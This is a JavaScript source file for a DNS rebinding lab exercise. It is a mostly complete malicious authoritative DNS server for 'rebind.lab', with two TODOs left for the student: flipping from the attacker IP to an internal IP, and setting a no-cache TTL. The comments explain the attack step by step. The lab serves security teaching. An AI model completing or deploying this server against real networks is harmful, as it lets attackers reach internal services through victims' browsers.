'use strict';

/*
 * Malicious authoritative DNS server for the DNS rebinding lab.
 * -----------------------------------------------------------------------------
 * This is the OTHER half of the attack (the exploit is the first half). It is
 * authoritative for `rebind.lab`. You — the attacker — control it.
 *
 * YOUR TASK: complete rebindAnswer() below so this resolver performs the actual
 * DNS rebind. Everything else (the dns2 server, IPv6/AAAA handling, upstream
 * forwarding, the per-victim clock) is already wired up.
 *
 * How the clock works: the first A query for `rebind.lab` starts a timer
 * (armedAt). `rebindAnswer` is then called with how many seconds have passed,
 * and decides which IP and TTL to return. After the full window the clock
 * resets, so the next page load starts a fresh cycle.
 *
 * Everything that is NOT a lab name is forwarded to a real upstream resolver so
 * the victim container keeps normal connectivity.
 */

const dns2 = require('dns2');
const { Packet } = dns2;

const REBIND_HOST = (process.env.REBIND_HOST || 'rebind.lab').toLowerCase();
const ATTACKER_IP = process.env.ATTACKER_IP || '10.88.0.10';
const INTERNAL_IP = process.env.INTERNAL_IP || '10.88.0.20';
const COLLECTOR_IP = process.env.COLLECTOR_IP || '10.88.0.11';
const REBIND_AFTER = parseInt(process.env.REBIND_AFTER_SECONDS || '5', 10);
const INTERNAL_HOLD = parseInt(process.env.INTERNAL_HOLD_SECONDS || '12', 10);
const UPSTREAM_DNS = process.env.UPSTREAM_DNS || '1.1.1.1';

// Stable helper names, always resolving to the same container.
const STATIC_RECORDS = {
  'attacker.lab': ATTACKER_IP,
  'internal.lab': INTERNAL_IP,
  'collector.lab': COLLECTOR_IP,
};

// ============================================================================
// YOUR REBIND LOGIC  (complete the two TODOs)
// ----------------------------------------------------------------------------
// Decide what to answer for an A query for rebind.lab. `secondsSinceFirstSeen`
// is how long ago the victim first resolved this name — your rebind clock.
//
// The whole point of DNS rebinding:
//   - For the first REBIND_AFTER seconds, send the victim to the ATTACKER
//     (10.88.0.10), so your lure page + exploit load from your own server.
//   - After that, hand out the INTERNAL service's IP (10.88.0.20) for the SAME
//     name. The hostname never changes, so the browser still thinks it is the
//     same origin — that flip is the rebind.
//   - Use a TTL that stops the browser from caching the answer, so it
//     re-resolves on the next connection and actually sees the new IP.
//
// Return { address, ttl }.
// ============================================================================
function rebindAnswer(secondsSinceFirstSeen) {
  // TODO 1 — choose the IP: ATTACKER_IP first, then INTERNAL_IP after
  //          REBIND_AFTER seconds have passed.
  const address = ATTACKER_IP; // <-- replace this

  // TODO 2 — choose the TTL that tells the browser to NEVER cache this record.
  const ttl = 30; // <-- replace this

  return { address, ttl };
}

function now() {
  return Date.now() / 1000;
}

function log(msg) {
  console.log(`[${new Date().toISOString()}] ${msg}`);
}

// ---- rebind clock ------------------------------------------------------------
let armedAt = 0; // epoch seconds when the current rebind cycle started

// ---- DNS server --------------------------------------------------------------
const upstream = dns2.UDPClient({ dns: UPSTREAM_DNS });

async function forward(name, type) {
  try {
    const result = await upstream(name, type);
    return result.answers || [];
  } catch (err) {
    log(`upstream error for ${name}: ${err.message}`);
    return [];
  }
}

const server = dns2.createServer({
  udp: true,
  handle: async (request, send) => {
    const response = Packet.createResponseFromRequest(request);
    const question = request.questions[0];
    if (!question) return send(response);

    const name = question.name.toLowerCase();
    const type = question.type;

    // Answer AAAA for lab names with NODATA so the browser uses the A record.
    if (type === Packet.TYPE.AAAA && (name === REBIND_HOST || STATIC_RECORDS[name])) {
      return send(response);
    }

    if (name === REBIND_HOST && type === Packet.TYPE.A) {
      // Start (or continue) the per-victim clock.
      if (!armedAt) {
        armedAt = now();
        log(`AUTO-ARM — clock started for ${REBIND_HOST}`);
      }
      const elapsed = now() - armedAt;

      // >>> your rebindAnswer() decides the IP and TTL <<<
      const { address, ttl } = rebindAnswer(elapsed);

      response.answers.push({
        name,
        type: Packet.TYPE.A,
        class: Packet.CLASS.IN,
        ttl,
        address,
      });
      log(`A ${name} -> ${address}  (ttl ${ttl}, t+${elapsed.toFixed(1)}s)`);

      // After the full window, reset so the next page load starts fresh.
      if (elapsed >= REBIND_AFTER + INTERNAL_HOLD) armedAt = 0;
      return send(response);
    }

    if (STATIC_RECORDS[name] && type === Packet.TYPE.A) {
      response.answers.push({
        name,
        type: Packet.TYPE.A,
        class: Packet.CLASS.IN,
        ttl: 30,
        address: STATIC_RECORDS[name],
      });
      return send(response);
    }

    // Anything else: forward upstream so the victim has normal connectivity.
    response.answers = await forward(question.name, type);
    return send(response);
  },
});

server.on('listening', () => {
  log('Malicious DNS server listening on udp/53');
  log(`  rebind host  : ${REBIND_HOST}`);
  log(`  attacker IP  : ${ATTACKER_IP}`);
  log(`  internal IP  : ${INTERNAL_IP}`);
  log(`  rebind after : ${REBIND_AFTER}s, internal hold : ${INTERNAL_HOLD}s`);
});
server.on('error', (err) => log(`dns error: ${err.message}`));
server.listen({ udp: { port: 53, address: '0.0.0.0', type: 'udp4' } });
